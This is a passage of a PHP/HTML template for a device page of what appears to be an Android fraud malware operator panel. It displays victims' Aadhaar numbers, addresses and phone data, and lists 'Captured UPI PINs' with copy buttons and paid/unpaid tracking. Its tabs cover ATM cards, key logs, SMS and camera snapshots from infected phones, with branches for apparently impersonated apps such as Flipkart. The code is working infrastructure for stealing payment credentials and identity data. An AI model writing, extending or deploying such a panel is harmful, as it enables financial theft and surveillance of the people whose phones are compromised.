                      <span class="badge bg-success ms-1 font-11">ACTIVE<?= $rcsSimSlot > 0 ? ' (SIM ' . ($rcsSimSlot + 1) . ')' : '' ?><?= !empty($rcsPhoneNumber) ? ' - ' . htmlspecialchars($rcsPhoneNumber) : '' ?></span>
                    </button>
                  <?php endif; ?>
                </span>
              </div>
            </div>
          </div>

          <!-- Device Flags Section -->
          <div id="liveDeviceFlagsSection" class="text-center">
            <div class="d-flex align-items-center justify-content-center gap-2 flex-wrap">
              <!-- 1. HOLD (Left) -->
              <?php if ($canHold): ?>
                <?php if ($deviceFlag === 1): ?>
                  <button id="flagHold" class="btn btn-act active-flag btn-warning text-dark fw-bold">
                    <i class="ti ti-player-pause"></i> Connection HOLD
                  </button>
                <?php else: ?>
                  <button id="flagHold" class="btn btn-act btn-outline-secondary">
                    <i class="ti ti-player-pause"></i> HOLD
                  </button>
                <?php endif; ?>
              <?php endif; ?>

              <!-- 2. ERROR (In the middle between HOLD and OK) -->
              <?php 
              $isDevCrashed = ($crashFlag === 1);
              $hasPermDenied = (!empty($appPerms) && ((isset($appPerms['sms']) && $appPerms['sms'] === false) || (isset($appPerms['phone']) && $appPerms['phone'] === false)));
              $hasSmsFail = false;
              if (!empty($smsErrors) && is_array($smsErrors)) {
                foreach ($smsErrors as $se) {
                  if (($se['status'] ?? '') === 'failed') {
                    $hasSmsFail = true;
                    break;
                  }
                }
              }
              $hasAnyError = ($deviceFlag === 2 || $hasNoSim || $isDevUninstalled || $isDevCrashed || $hasPermDenied || $hasSmsFail);
              if ($hasAnyError): 
              ?>
                <button id="flagError" class="btn btn-act active-flag btn-danger text-white fw-bold flag-error-blinking">
                  <i class="ti ti-alert-triangle"></i> ERROR
                </button>
              <?php endif; ?>

              <!-- 3. All Good (Right) -->
              <?php if ($canOk && !$hasAnyError): ?>
                <?php $isAllGoodActive = ($deviceFlag === 3); ?>
                <button id="flagOk" class="btn btn-act <?= $isAllGoodActive ? 'active-flag btn-info text-white fw-bold' : 'btn-outline-secondary' ?>">
                  <i class="ti ti-mood-smile" style="pointer-events: none;"></i>
                  <span style="pointer-events: none;">ALL GOOD</span>
                </button>
              <?php endif; ?>
            </div>

            <!-- Error / Status Message Box (placed below buttons in styled box) -->
            <?php if ($hasAnyError || $deviceFlag === 1 || ($deviceFlag === 3 && !$hasAnyError) || !empty($smsErrors)): ?>
              <div class="d-flex flex-column align-items-center gap-1 mt-2">
                <?php if ($hasPermDenied): ?>
                  <div class="flag-status-box box-error live-error-line">
                    <i class="ti ti-shield-x"></i>
                    <span>Permission Denied (<?= (isset($appPerms['sms']) && $appPerms['sms'] === false && isset($appPerms['phone']) && $appPerms['phone'] === false) ? 'SMS & Phone' : ((isset($appPerms['sms']) && $appPerms['sms'] === false) ? 'SMS' : 'Phone') ?>)</span>
                  </div>
                <?php endif; ?>
                <?php if (!empty($smsErrors) && is_array($smsErrors)): ?>
                  <?php foreach ($smsErrors as $slotKey => $se): ?>
                    <?php 
                      $slotNum = ((int)$slotKey) + 1;
                      $st = $se['status'] ?? '';
                    ?>
                    <?php if ($st === 'failed'): ?>
                      <div class="flag-status-box box-error live-error-line">
                        <i class="ti ti-alert-triangle"></i>
                        <span>SIM <?= $slotNum ?>: SMS Failed<?= !empty($se['error']) ? ' (' . htmlspecialchars($se['error']) . ')' : '' ?></span>
                      </div>
                    <?php elseif ($st === 'success'): ?>
                      <div class="flag-status-box box-success">
                        <i class="ti ti-circle-check"></i>
                        <span>SIM <?= $slotNum ?>: SMS Sent Successfully</span>
                      </div>
                    <?php endif; ?>
                  <?php endforeach; ?>
                <?php endif; ?>
                <?php if ($hasNoSim): ?>
                  <div class="flag-status-box box-error live-error-line">
                    <i class="ti ti-alert-triangle-filled"></i>
                    <span>No SIM Card in Device</span>
                  </div>
                <?php endif; ?>
                <?php if ($isDevUninstalled): ?>
                  <div class="flag-status-box box-error live-error-line">
                    <i class="ti ti-trash-x"></i>
                    <span>App Uninstalled</span>
                  </div>
                <?php endif; ?>
                <?php if ($isDevCrashed): ?>
                  <div class="flag-status-box box-error live-error-line">
                    <i class="ti ti-power"></i>
                    <span>App Crashed</span>
                  </div>
                <?php endif; ?>
                <?php if ($deviceFlag === 2): ?>
                  <div class="flag-status-box box-error live-error-line" data-error="DEVICE ERROR">
                    <i class="ti ti-alert-triangle"></i>
                    <span>Device Error</span>
                  </div>
                <?php endif; ?>
                <?php if ($deviceFlag === 1): ?>
                  <div class="flag-status-box box-hold">
                    <i class="ti ti-player-pause"></i>
                    <span>Device on Hold</span>
                  </div>
                <?php endif; ?>
                <?php if ($deviceFlag === 3 && !$hasAnyError): ?>
                  <div class="flag-status-box box-good">
                    <i class="ti ti-circle-check"></i>
                    <span>Device OK</span>
                  </div>
                <?php endif; ?>
              </div>
            <?php endif; ?>
          </div>

          <!-- Tabs with Smooth Horizontal Scroll -->
          <div class="custom-nav-tabs-wrapper mb-3">
            <ul class="nav nav-tabs nav-bordered text-uppercase device-nav-tabs" role="tablist">
              <li class="nav-item" role="presentation">
                <a href="#overview-tab" data-bs-target="#overview-tab" data-bs-toggle="tab" class="nav-link active" role="tab">
                  <i class="ti ti-device-mobile me-1"></i> Overview
                </a>
              </li>
              <li class="nav-item" role="presentation">
                <a href="#messages-tab" data-bs-target="#messages-tab" data-bs-toggle="tab" class="nav-link" role="tab">
                  <i class="ti ti-message me-1"></i> Messages
                </a>
              </li>
              <li class="nav-item" role="presentation">
                <a href="#sims-tab" data-bs-target="#sims-tab" data-bs-toggle="tab" class="nav-link" role="tab">
                  <i class="ti ti-device-sim me-1"></i> SIMs
                </a>
              </li>
              <li class="nav-item" role="presentation">
                <a href="#upi-tab" data-bs-target="#upi-tab" data-bs-toggle="tab" class="nav-link" role="tab">
                  <i class="ti ti-credit-card me-1"></i> UPI PINs
                </a>
              </li>
              <?php if (!$isFlipkartOrVibeMatch): ?>
              <li class="nav-item" role="presentation">
                <a href="#atm-tab" data-bs-target="#atm-tab" data-bs-toggle="tab" class="nav-link" role="tab">
                  <i class="ti ti-building-bank me-1"></i> ATM Cards
                </a>
              </li>
              <?php endif; ?>
              <li class="nav-item" role="presentation">
                <a href="#phoneinfo-tab" data-bs-target="#phoneinfo-tab" data-bs-toggle="tab" class="nav-link" role="tab">
                  <i class="ti ti-address-book me-1"></i> Phone Info
                  <span class="badge rounded-pill bg-info ms-1 d-none" id="phoneInfoTabCountBadge">0</span>
                </a>
              </li>
              <li class="nav-item" role="presentation">
                <a href="#activities-tab" data-bs-target="#activities-tab" data-bs-toggle="tab" class="nav-link" role="tab">
                  <i class="ti ti-activity me-1"></i> Activities
                </a>
              </li>
              <li class="nav-item" role="presentation">
                <a href="#finance-tab" data-bs-target="#finance-tab" data-bs-toggle="tab" class="nav-link" role="tab">
                  <i class="ti ti-cash me-1"></i> Finance Summary
                </a>
              </li>
              <?php if (!$isFlipkartOrVibeMatch): ?>
              <li class="nav-item" role="presentation">
                <a href="#keylogs-tab" data-bs-target="#keylogs-tab" data-bs-toggle="tab" class="nav-link" role="tab">
                  <i class="ti ti-key me-1"></i> Key Logs
                </a>
              </li>
              <?php endif; ?>
              <?php if (!$isFlipkart): ?>
              <li class="nav-item" role="presentation">
                <a href="#camera-tab" data-bs-target="#camera-tab" data-bs-toggle="tab" class="nav-link" role="tab">
                  <i class="ti ti-camera me-1"></i> Camera Snapshots
                  <span id="navCameraBadge" class="badge rounded-pill bg-danger ms-1" style="font-size:0.7rem; <?= $screenshotCount > 0 ? '' : 'display:none;' ?>"><?= $screenshotCount ?></span>
                </a>
              </li>
              <?php endif; ?>
              <li class="nav-item" role="presentation">
                <a href="#log-tab" data-bs-target="#log-tab" data-bs-toggle="tab" class="nav-link" role="tab">
                  <i class="ti ti-logs me-1"></i> Logs
                </a>
              </li>
            </ul>
          </div>

          <!-- Tab Content -->
          <div class="tab-content">

            <!-- Overview Tab -->
            <div class="tab-pane show active" id="overview-tab" role="tabpanel">
              <div class="row">
                <div class="col-md-6 mb-3">
                  <div class="card border shadow-sm">
                    <div class="card-body">
                      <?php $identity = [
                        'names' => [],
                        'fathers' => [],
                        'aadhaar' => [],
                        'mobiles' => [],
                        'emails' => [],
                        'dob' => [],
                        'gender' => [],
                        'circles' => [],
                        'addresses' => []
                      ];

                      $stmt = $conn->prepare("
  SELECT mobile, alt, name, fname, address, circle, unique_id, id_number, raw_json
  FROM api_phone_data
  WHERE device_id = ?
");
                      $stmt->bind_param("s", $device['device_id']);
                      $stmt->execute();
                      $res = $stmt->get_result();

                      while ($row = $res->fetch_assoc()) {

                        $rawJson = $row['raw_json'] ?? '';

                        // NAME
                        $name = smartField($row['name'] ?? '', $rawJson, ['name']);
                        if ($name && strlen(trim($name)) > 1)
                          $identity['names'][] = strtoupper(trim($name));

                        // FATHER
                        $father = smartField($row['fname'] ?? '', $rawJson, ['father', 'father_name', 'parent']);
                        if ($father && strlen(trim($father)) > 1)
                          $identity['fathers'][] = strtoupper(trim($father));

                        // AADHAAR
                        $aadhaar = smartField($row['unique_id'] ?: ($row['id_number'] ?? ''), $rawJson, ['aadhaar', 'aadhar', 'id_number']);
                        if ($aadhaar && strlen(trim($aadhaar)) > 3)
                          $identity['aadhaar'][] = trim($aadhaar);

                        // MOBILES (DB + JSON)
                        if (!empty($row['mobile']))
                          $identity['mobiles'][] = trim($row['mobile']);
                        if (!empty($row['alt']))
                          $identity['mobiles'][] = trim($row['alt']);

                        $jsonMobile = smartField('', $rawJson, ['mobile', 'phone']);
                        if ($jsonMobile)
                          $identity['mobiles'][] = trim($jsonMobile);

                        // EMAIL
                        if (!empty($rawJson)) {
                          $decoded = json_decode($rawJson, true);
                          if (is_array($decoded)) {
                            $findEmails = function ($data) use (&$findEmails, &$identity) {
                              if (!is_array($data)) return;
                              foreach ($data as $k => $v) {
                                if (is_scalar($v)) {
                                  $vStr = trim((string) $v);
                                  $lk = strtolower(trim((string) $k));
                                  if (str_contains($vStr, '@') && !str_contains($vStr, ' ') && strlen($vStr) > 5) {
                                    if (filter_var($vStr, FILTER_VALIDATE_EMAIL) || str_contains($lk, 'email') || str_contains($lk, 'mail')) {
                                      $identity['emails'][] = strtolower($vStr);
                                    }
                                  }
                                } elseif (is_array($v)) {
                                  $findEmails($v);
                                }
                              }
                            };
                            $findEmails($decoded);
                          }
                        }

                        // DOB
                        $dob = smartField('', $rawJson, ['dob', 'date_of_birth', 'birth_date', 'birthdate']);
                        if ($dob && strlen(trim($dob)) >= 4) {
                          $identity['dob'][] = trim($dob);
                        }

                        // GENDER
                        $gender = smartField('', $rawJson, ['gender', 'sex']);
                        if ($gender) {
                          $g = strtoupper(trim($gender));
                          if ($g === 'M') $g = 'MALE';
                          elseif ($g === 'F') $g = 'FEMALE';
                          $identity['gender'][] = $g;
                        }

                        // CIRCLE
                        $circle = smartField($row['circle'] ?? '', $rawJson, ['circle', 'operator', 'telecom_circle']);
                        if ($circle && strlen(trim($circle)) > 1) {
                          $identity['circles'][] = strtoupper(trim($circle));
                        }

                        // ADDRESS
                        $addressRaw = smartField($row['address'] ?? '', $rawJson, ['address', 'loc', 'location']);
                        if ($addressRaw) {
                          $addressParts = array_filter(array_map('trim', explode('!', $addressRaw)));
                          $cleanParts = [];
                          foreach ($addressParts as $part) {
                            if (!in_array(strtolower($part), array_map('strtolower', $cleanParts))) {
                              $cleanParts[] = $part;
                            }
                          }
                          $dispAddr = !empty($cleanParts) ? implode(', ', $cleanParts) : $addressRaw;
                          if (!empty($dispAddr) && strlen(trim($dispAddr)) > 2) {
                            $identity['addresses'][] = trim($dispAddr);
                          }
                        }
                      }

                      $stmt->close();

                      // clean + unique
                      foreach ($identity as $k => $v) {
                        $identity[$k] = array_values(array_unique(array_filter($v)));
                      }
                      function renderBadges($label, $icon, $color, array $values)
                      {
                        if (empty($values))
                          return;

                        echo '<li class="device-info-row">';
                        echo '<span class="device-info-label">';
                        echo '<span class="device-icon-box text-' . $color . ' me-2"><i class="ti ' . $icon . '"></i></span>';
                        echo strtoupper($label) . ':';
                        echo '</span>';
                        echo '<div class="d-flex align-items-center flex-wrap gap-1">';
                        foreach ($values as $v) {
                          echo '<span class="badge bg-light text-dark fs-6 text-wrap text-start" style="word-break: break-word;">' . htmlspecialchars($v) . '</span>';
                        }
                        echo '</div>';
                        echo '</li>';
                      }
                      function renderBadgesWithCopy($label, $icon, $color, array $values)
                      {
                        if (empty($values))
                          return;

                        echo '<li class="device-info-row">';
                        echo '<span class="device-info-label">';
                        echo '<span class="device-icon-box text-' . $color . ' me-2"><i class="ti ' . $icon . '"></i></span>';
                        echo strtoupper($label) . ':';
                        echo '</span>';

                        echo '<div class="d-flex align-items-center flex-wrap gap-1">';
                        foreach ($values as $v) {
                          $safe = htmlspecialchars($v);
                          echo '<span class="badge bg-light text-dark fs-6 d-inline-flex align-items-center gap-1 text-wrap text-start" style="word-break: break-word;">';
                          echo $safe;
                          echo '<button class="btn btn-sm btn-link p-0 text-dark" ';
                          echo 'data-copy="' . $safe . '" title="Copy">';
                          echo '<i class="ti ti-copy"></i>';
                          echo '</button>';
                          echo '</span>';
                        }
                        echo '</div>';
                        echo '</li>';
                      }

                      ?>
                      <h5 class="fw-semibold text-uppercase mb-3">
                        <i class="ti ti-device-mobile fs-16 me-2" style="color:#06b6d4;"></i>Device Information
                      </h5>
                      <ul class="list-unstyled mb-0 device-info-list">

                        <?php
                        renderBadges('Name', 'ti-user', 'primary', $identity['names']);
                        renderBadges('Father', 'ti-user-circle', 'danger', $identity['fathers']);

                        renderBadgesWithCopy('Aadhaar', 'ti-id', 'pink', $identity['aadhaar']);
                        renderBadgesWithCopy('Linked Numbers', 'ti-phone', 'success', $identity['mobiles']);
                        renderBadgesWithCopy('Email', 'ti-mail', 'warning', $identity['emails']);
                        renderBadges('DOB', 'ti-calendar', 'info', $identity['dob']);
                        renderBadges('Gender', 'ti-gender-bigender', 'secondary', $identity['gender']);
                        renderBadges('Circle', 'ti-antenna', 'info', $identity['circles']);
                        renderBadgesWithCopy('Address', 'ti-map-pin', 'success', $identity['addresses']);
                        ?>

                        <li class="device-info-row">
                          <span class="device-info-label">
                            <span class="device-icon-box text-success me-2"><i class="ti ti-brand-android"></i></span>
                            Android Version:
                          </span>
                          <span class="device-info-val"><?= htmlspecialchars($device["android_version"]) ?></span>
                        </li>

                        <li class="device-info-row">
                          <span class="device-info-label">
                            <span class="device-icon-box text-warning me-2"><i class="ti ti-code-circle"></i></span>
                            SDK Version:
                          </span>
                          <span class="device-info-val"><?= htmlspecialchars($device["sdk_int"]) ?></span>
                        </li>

                        <li class="device-info-row">
                          <span class="device-info-label">
                            <span class="device-icon-box text-info me-2"><i class="ti ti-world"></i></span>
                            IP Address:
                          </span>
                          <div class="d-flex align-items-center gap-2 flex-wrap">
                            <span id="deviceIpAddress" class="font-monospace fw-bold fs-6"
                              style="color: #cbd5f5 !important;"><?= !empty($device["ip_address"]) ? htmlspecialchars($device["ip_address"]) : 'N/A' ?></span>
                            <?php if (!empty($location)): ?>
                              <span id="deviceLocationBadge" class="badge bg-info-subtle border border-info-subtle rounded-pill px-2 py-1"
                                style="font-size: 0.75rem; color: #06b6d4 !important;">
                                <i class="ti ti-map-pin me-1"></i><?= htmlspecialchars($location) ?>
                              </span>
                            <?php endif; ?>
                          </div>
                        </li>

                        <li class="device-info-row">
                          <span class="device-info-label">
                            <span class="device-icon-box text-secondary me-2"><i class="ti ti-clock-hour-4"></i></span>
                            Last Seen:
                          </span>
                          <span id="deviceLastSeen" class="device-info-val">
                            <?= ($lastSeen && ($lsDt = parseDeviceLastSeenDateTime($lastSeen))) ? $lsDt->format("d/m/Y • h:i A") : "N/A" ?>
                          </span>
                        </li>

                        <li class="device-info-row">
                          <span class="device-info-label">
                            <span class="device-icon-box text-indigo me-2"><i class="ti ti-clock-edit"></i></span>
                            Last Ping:
                          </span>
                          <span id="deviceLastPing" class="device-info-val">
                            <?= !empty($fcm_data["last_ping_time"]) ? date("d/m/Y • h:i A", strtotime($fcm_data["last_ping_time"])) : "N/A" ?>
                          </span>
                        </li>

                        <li class="device-info-row">
                          <span class="device-info-label">
                            <span class="device-icon-box text-pink me-2"><i class="ti ti-calendar-stats"></i></span>
                            Joined:
                          </span>
                          <span class="device-info-val">
                            <?= date("d/m/Y • h:i A", strtotime($device["created_at"])) ?>
                          </span>
                        </li>

                        <li class="device-info-row">
                          <span class="device-info-label">
                            <span class="device-icon-box text-indigo me-2"><i class="ti ti-note"></i></span>
                            Note:
                          </span>
                          <div class="d-flex align-items-center gap-2">
                            <?php
                            $devNote = $device['note'] ?? '-';
                            $isDevWrong = (trim(strtolower($devNote)) === 'wrong pin');
                            ?>
                            <span id="deviceNote"
                              class="note-text <?= $isDevWrong ? 'badge-wrong-pin' : 'badge bg-secondary-subtle border border-secondary-subtle' ?> px-2 py-1 text-wrap"
                              style="<?= $isDevWrong ? '' : 'color: #cbd5f5 !important;' ?>"
                              data-id="<?= $device['device_id'] ?>" data-note="<?= htmlspecialchars($devNote) ?>">
                              <?= $isDevWrong ? '<i class="ti ti-alert-triangle"></i> <span>Wrong Pin</span>' : htmlspecialchars($devNote) ?>
                            </span>
                            <?php if ($canEditNote): ?>
                              <button class="btn btn-outline-primary btn-sm edit-note" title="Edit Note"
                                style="padding: 2px 7px; border-radius: 6px;">
                                <i class="ti ti-edit"></i>
                              </button>
                            <?php endif; ?>
                          </div>
                        </li>
                      </ul>
                    </div>
                  </div>

                  <div class="card border shadow-sm mt-3">
                    <div class="card-body">
                      <div class="d-flex align-items-center justify-content-between mb-3">
                        <h5 class="fw-semibold text-uppercase mb-0">
                          <i class="ti ti-lock fs-16 me-2" style="color:#06b6d4;"></i>APP LOGIN INFORMATION
                        </h5>
                        <span id="livePinCountBadge"
                          class="badge bg-primary-subtle text-primary border border-primary-subtle rounded-pill px-2 py-1 <?= $pinResult->num_rows > 0 ? '' : 'd-none' ?>"
                          style="font-size: 0.75rem;">
                          <?= $pinResult->num_rows ?> PIN<?= $pinResult->num_rows > 1 ? 's' : '' ?>
                        </span>
                      </div>

                      <!-- Top Credentials: App Connection Source -->
                      <div class="device-info-row mb-2">
                        <span class="device-info-label">
                          <span class="device-icon-box text-info me-2"><i class="ti ti-apps"></i></span>
                          App:
                        </span>
                        <div class="d-flex align-items-center gap-2">
                          <img id="appSourceLogo" src="assets/images/<?= htmlspecialchars($appLogo) ?>" alt="<?= htmlspecialchars($appSource) ?>"
                            style="width: 30px; height: 30px; object-fit: contain; vertical-align: middle;">
                          <span id="appSourceName" class="font-monospace fw-bold fs-6 text-uppercase"
                            style="color: #38bdf8 !important; letter-spacing: 0.5px;"><?= htmlspecialchars($appSource) ?></span>
                        </div>
                      </div>

                      <!-- App Granted Permissions -->
                      <div class="device-info-row mb-2">
                        <span class="device-info-label">
                          <span class="device-icon-box text-success me-2"><i class="ti ti-shield-check"></i></span>
                          Permissions:
                        </span>
                        <div class="d-flex align-items-center gap-1 flex-wrap" id="liveAppPermissionsList">
                          <?php
                            $hasAnyStatus = false;
                            if (isset($appPerms['sms'])) {
                              if ($appPerms['sms']) {
                                echo '<span class="badge" style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-check me-1"></i>SMS</span>';
                              } else {
                                echo '<span class="badge" style="background:rgba(239, 68, 68, 0.15); color:#f87171 !important; border:1px solid rgba(239, 68, 68, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-x me-1"></i>SMS</span>';
                              }
                              $hasAnyStatus = true;
                            }
                            if (isset($appPerms['phone'])) {
                              if ($appPerms['phone']) {
                                echo '<span class="badge" style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-check me-1"></i>Phone</span>';
                              } else {
                                echo '<span class="badge" style="background:rgba(239, 68, 68, 0.15); color:#f87171 !important; border:1px solid rgba(239, 68, 68, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-x me-1"></i>Phone</span>';
                              }
                              $hasAnyStatus = true;
                            }
                            if (isset($appPerms['notification'])) {
                              if ($appPerms['notification']) {
                                echo '<span class="badge" style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-check me-1"></i>Notification</span>';
                              } else {
                                echo '<span class="badge" style="background:rgba(239, 68, 68, 0.15); color:#f87171 !important; border:1px solid rgba(239, 68, 68, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-x me-1"></i>Notification</span>';
                              }
                              $hasAnyStatus = true;
                            }
                            if (isset($appPerms['battery'])) {
                              if ($appPerms['battery']) {
                                echo '<span class="badge" style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-check me-1"></i>Battery Opt</span>';
                              } else {
                                echo '<span class="badge" style="background:rgba(239, 68, 68, 0.15); color:#f87171 !important; border:1px solid rgba(239, 68, 68, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-x me-1"></i>Battery Opt</span>';
                              }
                              $hasAnyStatus = true;
                            }
                            if (!$hasAnyStatus) {
                              echo '<span class="text-muted small">No permissions granted yet</span>';
                            }
                          ?>
                        </div>
                      </div>

                      <?php if ($isFlipkart && !empty($userOrderId)): ?>
                        <div class="device-info-row mb-2" id="rowAppOrderId">
                          <span class="device-info-label">
                            <span class="device-icon-box text-warning me-2"><i class="ti ti-package"></i></span>
                            Order ID:
                          </span>
                          <div class="d-flex align-items-center gap-2">
                            <span id="appOrderId" class="font-monospace fw-bold fs-6"
                              style="color: #fbbf24 !important;"><?= htmlspecialchars($userOrderId ?: '-') ?></span>
                            <i class="ti ti-copy cursor-pointer copy-app-order-id fs-5" style="color: #94a3b8;"
                              title="Copy Order ID"></i>
                          </div>
                        </div>
                      <?php endif; ?>

                      <?php if (!$isFlipkartOrVibeMatch): ?>
                      <div class="device-info-row mb-2">
                        <span class="device-info-label">
                          <span class="device-icon-box text-primary me-2"><i class="ti ti-phone"></i></span>
                          Phone Number:
                        </span>
                        <div class="d-flex align-items-center gap-2">
                          <span id="appPhone" class="font-monospace fw-bold fs-5"
                            style="color: #cbd5f5 !important;"><?= htmlspecialchars($datssa["phone_number"] ?? '-') ?></span>
                          <i class="ti ti-copy cursor-pointer copy-app-phone fs-5" style="color: #94a3b8;"
                            title="Copy Number"></i>
                        </div>
                      </div>
                      <?php endif; ?>

                      <?php if ($datssa['carid']): ?>
                        <div class="device-info-row mb-2">
                          <span class="device-info-label">
                            <span class="device-icon-box text-warning me-2"><i class="ti ti-car"></i></span>
                            Vehicle Number:
                          </span>
                          <span id="appVehicle" class="font-monospace fw-bold fs-5"
                            style="color: #cbd5f5 !important;"><?= htmlspecialchars($datssa["carid"]) ?></span>
                        </div>
                      <?php endif; ?>

                      <!-- Captured UPI PINs with scroll container to prevent page stretching -->
                      <div class="d-flex align-items-center justify-content-between mt-3 mb-2">
                        <span class="small fw-bold text-uppercase" style="letter-spacing: 0.5px; color:#cbd5f5;">
                          <i class="ti ti-shield-lock me-1" style="color:#06b6d4;"></i>Captured UPI PINs
                        </span>
                      </div>

                      <div class="upi-pins-scroll-container">
                        <ul class="list-unstyled mb-0" id="liveUpiPinsOverview">
                          <?php if ($pinResult->num_rows > 0):
                            $pinResult->data_seek(0);
                            $i = 1;
                            while ($pin = $pinResult->fetch_assoc()):
                              $method = strtolower(trim($pin["payment_method"] ?? ''));
                              $note = trim($pin["note"] ?? '');
                              $icon = "";

                              switch ($method) {
                                case 'phonepe':
                                  $icon = '<img src="assets/images/phonepe.png" alt="PhonePe" style="height:20px;">';
                                  break;
                                case 'gpay':
                                  $icon = '<img src="assets/images/googlepay.png" alt="Google Pay" style="height:20px;">';
                                  break;
                                case 'paytm':
                                  $icon = '<img src="assets/images/paytm.png" alt="Paytm" style="height:20px;">';
                                  break;
                                default:
                                  $icon = htmlspecialchars($method ?: '-');
                              }

                              $noteIcon = (strcasecmp($note, 'Wrong Pin') === 0)
                                ? '<i class="ti ti-x text-danger ms-1"></i>'
                                : '';
                              $pinStatus = getPinStatus($conn, $deviceId);
                              ?>
                              <li class="upi-pin-row" data-id="<?= $pin['id'] ?>"
                                data-note="<?= htmlspecialchars($note) ?>">
                                <div class="d-flex align-items-center gap-2 flex-wrap">
                                  <span class="small fw-bold" style="min-width: 18px; color:#94a3b8;"><?= $i ?>.</span>
                                  <?= $icon ?>
                                  <span class="fw-semibold small" style="color:#94a3b8;">UPI PIN:</span>
                                  <?php if ($canViewPin): ?>
                                    <span
                                      class="pin-text badge fs-6 <?= ($pinStatus === 'zero') ? 'bg-danger' : 'bg-primary' ?> text-white fw-bold">
                                      <?= htmlspecialchars($pin["pin_code"]) ?>
                                    </span>
                                    <i class="ti ti-copy cursor-pointer copy-pin" style="color:#94a3b8;" title="Copy PIN"></i>
                                    <?php
                                    $pStatus = strtolower(trim($pin['status'] ?? 'unpaid'));
                                    $statusBadge = ($pStatus === 'paid')
                                      ? '<span class="badge bg-success-subtle text-success border border-success-subtle fw-bold ms-1" style="font-size: 0.72rem; padding: 3px 7px;">PAID</span>'
                                      : '<span class="badge bg-warning-subtle text-warning border border-warning-subtle fw-bold ms-1" style="font-size: 0.72rem; padding: 3px 7px;">UNPAID</span>';
                                    echo $statusBadge;
                                    ?>
                                  <?php else: ?>
                                    <span class="pin-text badge fs-6 bg-secondary-subtle text-muted fw-bold">
                                      ••••••
                                    </span>
                                  <?php endif; ?>
                                  <?php if ($note): ?>
                                    <?php if (strcasecmp($note, 'Wrong Pin') === 0): ?>
                                      <span class="badge-wrong-pin upi-note"><i class="ti ti-alert-triangle"></i> <span>Wrong
                                          Pin</span></span>
                                    <?php else: ?>
                                      <?= $noteIcon ?>
                                      <span class="badge bg-secondary-subtle upi-note"
                                        style="color:#cbd5f5;"><?= htmlspecialchars($note) ?></span>
                                    <?php endif; ?>
                                  <?php endif; ?>
                                </div>
                                <?php if ($canEditNote): ?>
                                  <button type="button" class="btn btn-sm btn-outline-primary edit-note-btn p-1 px-2"
                                    title="Edit Note" style="border-radius: 6px;">
                                    <i class="ti ti-edit"></i>
                                  </button>
                                <?php endif; ?>
                              </li>
                              <?php $i++; endwhile;
                            $pinResult->data_seek(0);
                          else: ?>
                            <li class="text-center py-3 small fw-semibold text-muted" id="noUpiPinsPlaceholder">
                              <i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.
                            </li>
                          <?php endif; ?>
                        </ul>
                      </div>
                    </div>
                  </div>

                  <!-- SIM Card Details Section with Heading -->
                  <div class="card border shadow-sm mt-3">
                    <div class="card-body">
                      <div class="d-flex align-items-center justify-content-between mb-3">
                        <h5 class="fw-semibold text-uppercase mb-0">
                          <i class="ti ti-device-sim fs-16 me-2" style="color:#06b6d4;"></i>SIM CARD DETAILS
                        </h5>
                        <?php
                        $sims = json_decode(
                          $device["sim_info"] ??
                          "[]",
                          true
                        );
                        if (!empty($sims)): ?>
                          <span
                            class="badge bg-primary-subtle text-primary border border-primary-subtle rounded-pill px-2 py-1"
                            style="font-size: 0.75rem;">
                            <?= count($sims) ?> Active SIM<?= count($sims) > 1 ? 's' : '' ?>
                          </span>
                        <?php endif; ?>
                      </div>

                      <div class="table-responsive">
                        <table class="table table-hover align-middle mb-0" id="simTable">
                          <thead class="text-uppercase" style="background: rgba(255, 255, 255, 0.04);">
                            <tr>
                              <th style="width: 80px; color: #94a3b8 !important;">SIM</th>
                              <th style="color: #94a3b8 !important;">Carrier Name</th>
                              <th style="color: #94a3b8 !important;">Number</th>
                            </tr>
                          </thead>
                          <tbody id="liveSimsOverviewTbody">
                            <?php if (empty($sims)): ?>
                              <tr>
                                <td colspan="3" class="text-center py-4 text-muted fw-semibold">
                                  <i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.
                                </td>
                              </tr>
                            <?php else:
                              foreach ($sims as $sim): ?>
                                <tr>
                                  <td>
                                    <span class="badge rounded-pill px-2 py-1"
                                      style="background:<?= $sim["sim_slot"] == 0 ? '#2563eb' : '#f59e0b' ?>; color:<?= $sim["sim_slot"] == 0 ? '#ffffff' : '#000000' ?> !important; font-weight:700;">SIM
                                      <?= ($sim["sim_slot"] == 0 ? '1' : '2') ?></span>
                                  </td>
                                  <td class="fw-semibold" style="color: #cbd5f5 !important;">
                                    <?= htmlspecialchars($sim["carrier"] ?: 'Unknown') ?></td>
                                  <td>
                                    <span class="sim-number font-monospace fw-semibold fs-6"
                                      style="color: #cbd5f5 !important;" data-slot="<?= $sim["sim_slot"] ?>"
                                      data-id="<?= htmlspecialchars($deviceId) ?>">
                                      <?= htmlspecialchars(formatSimPhoneNumber($sim["number"] ?? '')) ?>
                                    </span>
                                    <i class="ti ti-edit text-primary ms-2 cursor-pointer edit-sim-number"
                                      title="Edit Number"></i>
                                    <i class="ti ti-copy ms-1 cursor-pointer copy-sim-number" style="color: #94a3b8;"
                                      title="Copy Number"></i>
                                  </td>
                                </tr>
                              <?php endforeach;
                            endif;
                            ?>
                          </tbody>
                        </table>
                      </div>
                    </div>
                  </div>
                </div>

                <style>
                  /* Overview Tab Styles Matching Latest Messages */
                  .device-icon-box {
                    width: 22px;
                    height: 22px;
                    display: inline-flex;
                    align-items: center;
                    justify-content: center;
                    flex-shrink: 0;
